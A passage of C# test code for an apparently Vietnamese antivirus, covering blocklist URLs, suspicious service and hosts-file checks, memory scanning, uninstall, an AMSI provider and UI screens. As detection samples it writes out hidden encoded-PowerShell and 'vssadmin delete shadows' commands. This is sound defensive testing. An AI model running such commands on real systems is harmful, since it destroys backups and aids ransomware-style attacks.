            Check("chặn web: có khóa thì ưu tiên nguồn URLhaus chính thức và có dự phòng", withKey.Count == 2 && withKey[0] == WebGuard.OfficialUrl.Replace("{KEY}", Uri.EscapeDataString("K+1")) && withKey[1] == WebGuard.KeylessUrl);
            var custom = WebGuard.UrlCandidates("https://example.test/{KEY}/hosts", "abc");
            Check("chặn web: URL riêng thay {KEY}", custom.Count == 1 && custom[0] == "https://example.test/abc/hosts");
            bool needKey = false;
            try { WebGuard.UrlCandidates("https://example.test/{KEY}/hosts", ""); }
            catch (System.IO.InvalidDataException) { needKey = true; }
            Check("chặn web: URL cần khóa báo lỗi khi chưa có khóa", needKey);
        }

        static void SystemScanTests(Engine e)
        {
            Check("hệ thống: dịch vụ chạy từ AppData là đáng ngờ", SystemScan.IsSuspiciousServicePath("\"C:\\Users\\X\\AppData\\Local\\Temp\\svc.exe\" -k"));
            Check("hệ thống: dịch vụ chạy PowerShell là đáng ngờ", SystemScan.IsSuspiciousServicePath("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -enc AAAA"));
            Check("hệ thống: dịch vụ chạy PowerShell có ngoặc kép là đáng ngờ", SystemScan.IsSuspiciousServicePath("\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -enc AAAA"));
            Check("hệ thống: dịch vụ chuẩn không báo", !SystemScan.IsSuspiciousServicePath("C:\\Windows\\System32\\svchost.exe -k netsvcs"));
            string domain;
            Check("hệ thống: hosts chặn tên miền cập nhật/diệt virus là đáng ngờ", SystemScan.IsSuspiciousHostsLine("0.0.0.0 windowsupdate.microsoft.com", out domain) && domain == "windowsupdate.microsoft.com");
            Check("hệ thống: hosts chặn tên miền thường không báo", !SystemScan.IsSuspiciousHostsLine("127.0.0.1 olive.com", out domain));
            Check("hệ thống: bỏ qua dòng chú thích hosts", !SystemScan.IsSuspiciousHostsLine("# 0.0.0.0 microsoft.com", out domain));
            var paths = SystemScan.ExtractPaths("\"C:\\Program Files\\App\\a.exe\" --x").ToList();
            Check("hệ thống: tách đường dẫn từ lệnh tự khởi động", paths.Contains("C:\\Program Files\\App\\a.exe"));
            var autos = SystemScan.Autostart();
            Check("hệ thống: đọc được danh sách tự khởi động", autos != null);
            Check("dịch vụ: nhận ra dịch vụ đang chạy", ServiceHost.IsRunning("EventLog"));
            Check("dịch vụ: dịch vụ không tồn tại thì không chạy", !ServiceHost.IsRunning("justAVKhongTonTai"));
            long now = DateTime.UtcNow.Ticks;
            Check("lịch quét: chưa từng quét thì đến hạn", Scheduler.IsDue("", now, 24));
            Check("lịch quét: mới quét 1 giờ trước thì chưa đến hạn", !Scheduler.IsDue((now - TimeSpan.FromHours(1).Ticks).ToString(), now, 24));
            Check("lịch quét: quét 25 giờ trước thì đến hạn", Scheduler.IsDue((now - TimeSpan.FromHours(25).Ticks).ToString(), now, 24));
        }

        static void MemoryScanTests(Engine e, string dir)
        {
            Directory.CreateDirectory(dir);
            string exe = Path.Combine(dir, "memhelper.exe");
            string src = "using System; using System.Text; class P { static byte[] keep; static void Main() { keep = Encoding.ASCII.GetBytes(string.Join(\"-\", new[]{\"LACHAN\",\"ANTIVIRUS\",\"TEST\",\"FILE\"})); Console.WriteLine(\"ready\"); System.Threading.Thread.Sleep(30000); } }";
            Compile(src, exe);
            var p = Process.Start(new ProcessStartInfo(exe) { UseShellExecute = false, CreateNoWindow = true, RedirectStandardOutput = true });
            try
            {
                if (p != null)
                {
                    p.StandardOutput.ReadLine();
                    Thread.Sleep(400);
                    int regions;
                    var found = MemoryScan.ScanPid(e, p.Id, out regions);
                    Check("bộ nhớ: phát hiện mẫu thử trong tiến trình đang chạy", found.Any(r => r.Threat == "Memory.MaDocTrongBoNho" && r.NoFile));
                    Check("bộ nhớ: đã đọc vùng nhớ riêng", regions > 0);
                }
                else Check("bộ nhớ: chạy được tiến trình kiểm thử", false);
            }
            finally
            {
                if (p != null) { try { if (!p.HasExited) p.Kill(); } catch (Exception) { } p.Dispose(); }
            }
        }

        static void RuleFileTests(string root)
        {
            Check("bộ luật: đủ mẫu dòng lệnh [" + RuleFile.Lines("CMD").Count() + "]", RuleFile.Lines("CMD").Count() == 28);
            string raw = Encoding.ASCII.GetString(File.ReadAllBytes(System.Reflection.Assembly.GetExecutingAssembly().Location));
            Check("bộ luật: không nằm nguyên văn trong exe", raw.IndexOf("SCRIPT|", StringComparison.Ordinal) < 0);

            // Gỡ cài đặt: exe đang chạy phải rời khỏi thư mục cài và thư mục bị xóa.
            string dir = Path.Combine(root, "go-cai"), exe = Path.Combine(dir, "chay.exe"), cwd = Environment.CurrentDirectory;
            Directory.CreateDirectory(dir);
            File.Copy(Path.Combine(Environment.SystemDirectory, "ping.exe"), exe);
            var old = new HashSet<string>(Directory.GetFiles(Path.GetTempPath(), "justAV-removed-*.tmp"));
            using (var p = Process.Start(new ProcessStartInfo(exe, "-n 30 127.0.0.1") { UseShellExecute = false, CreateNoWindow = true, WorkingDirectory = Path.GetTempPath() }))
            {
                Thread.Sleep(500);
                bool running = !p.HasExited;
                Setup.RemoveRunningExe(exe, dir);
                Check("gỡ cài đặt: dời exe đang chạy và xóa thư mục", running && !p.HasExited && !Directory.Exists(dir));
                if (!p.HasExited) { p.Kill(); p.WaitForExit(); }
            }
            Environment.CurrentDirectory = cwd;
            foreach (string f in Directory.GetFiles(Path.GetTempPath(), "justAV-removed-*.tmp")) if (!old.Contains(f)) File.Delete(f);
        }

        static void AmsiProviderTests()
        {
            string dll = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, @"..\..\JustAV.Amsi.dll");
            if (!File.Exists(dll)) dll = Path.Combine(Environment.CurrentDirectory, "JustAV.Amsi.dll");
            Check("AMSI provider: có tệp JustAV.Amsi.dll", File.Exists(dll));
            if (!File.Exists(dll)) return;
            var asm = System.Reflection.Assembly.LoadFrom(Path.GetFullPath(dll));
            var t = asm.GetType("JustAV.Amsi.AmsiProvider");
            var score = t == null ? null : t.GetMethod("ScoreBytes", System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static);
            if (score == null) { Check("AMSI provider: có hàm ScoreBytes", false); return; }
            int bad = (int)score.Invoke(null, new object[] { A("powershell -w hidden -enc AAAA; vssadmin delete shadows /all") });
            int clean = (int)score.Invoke(null, new object[] { A("Get-ChildItem C:\\Users") });
            Check("AMSI provider: chấm điểm script độc hại >= ngưỡng [" + bad + "]", bad >= 50);
            Check("AMSI provider: script lành dưới ngưỡng [" + clean + "]", clean < 50);
        }

        // Dựng giao diện thật và chụp từng trang vào tests\out.
        static void Screens(string root, string data)
        {
            Application.EnableVisualStyles();
            var bf = System.Reflection.BindingFlags.NonPublic | System.Reflection.BindingFlags.Instance;
            string sample = Path.Combine(root, "scan"); Directory.CreateDirectory(sample);
            string a = Path.Combine(sample, "mau-thu.txt"), b2 = Path.Combine(sample, "xoa-backup.bat");
            File.WriteAllText(a, "ui " + Engine.TestMarker); File.WriteAllText(b2, "vssadmin delete shadows");
            using (var core = new Core(data))
            {
                using (var form = new MainForm(core))
                {
                    form.ShowInTaskbar = false; form.Show();
                    typeof(MainForm).GetMethod("StartScan", bf).Invoke(form, new object[] { "Quét thử", Targets.Walk(sample) });
                    var until = DateTime.Now.AddSeconds(3);
                    while (DateTime.Now < until) { Application.DoEvents(); Thread.Sleep(20); }
                    Check("giao diện hiển thị 2 phát hiện", ((ListView)typeof(MainForm).GetField("found", bf).GetValue(form)).Items.Count == 2);
                    File.WriteAllLines(WebGuard.CacheFile(data), Enumerable.Range(0, 5000).Select(i => "xau" + i.ToString("0000") + ".example.test"));
                    for (int i = 0; i < 7; i++) { form.ShowPage(i); Shot(form, "page" + i); }
                    var web = (ListView)typeof(MainForm).GetField("webList", bf).GetValue(form);
                    int all = web.VirtualListSize;
                    Check("web bị chặn: hiện toàn bộ danh sách [" + all + "]", all >= 5000);
                    ((TextBox)typeof(MainForm).GetField("webSearch", bf).GetValue(form)).Text = "XAU0042";
                    Check("web bị chặn: tìm kiếm không phân biệt hoa thường", web.VirtualListSize == 1 && web.Items[0].SubItems[1].Text == "xau0042.example.test");
                    Shot(form, "page6-search");
                    bool dark = Theme.Dark;
                    Theme.Set(!dark); Shot(form, "page6-theme"); Theme.Set(dark);
                    Check("web bị chặn: đổi giao diện sáng/tối không lỗi", web.VirtualListSize == 1);
                    form.Close();
                }
                var r = core.Engine.ScanFile(a); var f1 = new Finding { Result = r, Item = core.Quarantine.Add(r) };
                using (var al = new AlertForm(core, f1)) { al.Show(); al.SetWaiting(3); Shot(al, "alert1"); al.Close(); }
                Check("đóng cảnh báo mà không trả lời: vẫn cách ly", !File.Exists(a) && core.Quarantine.List().Count == 1);
                Check("chọn khôi phục và tin cậy", AlertForm.Apply(core, f1, Choice.Trust) == null && File.Exists(a) && core.Engine.ScanFile(a).Level == Level.Clean);
                var f2 = new Finding { Result = core.Engine.ScanFile(b2) };
                using (var al = new AlertForm(core, f2)) { al.Show(); Shot(al, "alert2"); al.Close(); }
                Check("chọn cách ly", AlertForm.Apply(core, f2, Choice.Keep) == null && !File.Exists(b2));
                var item = core.Quarantine.List()[0];
                Check("chọn xóa vĩnh viễn", AlertForm.Apply(core, new Finding { Result = f2.Result, Item = item }, Choice.Delete) == null && core.Quarantine.List().Count == 0);
            }
        }
    }
}
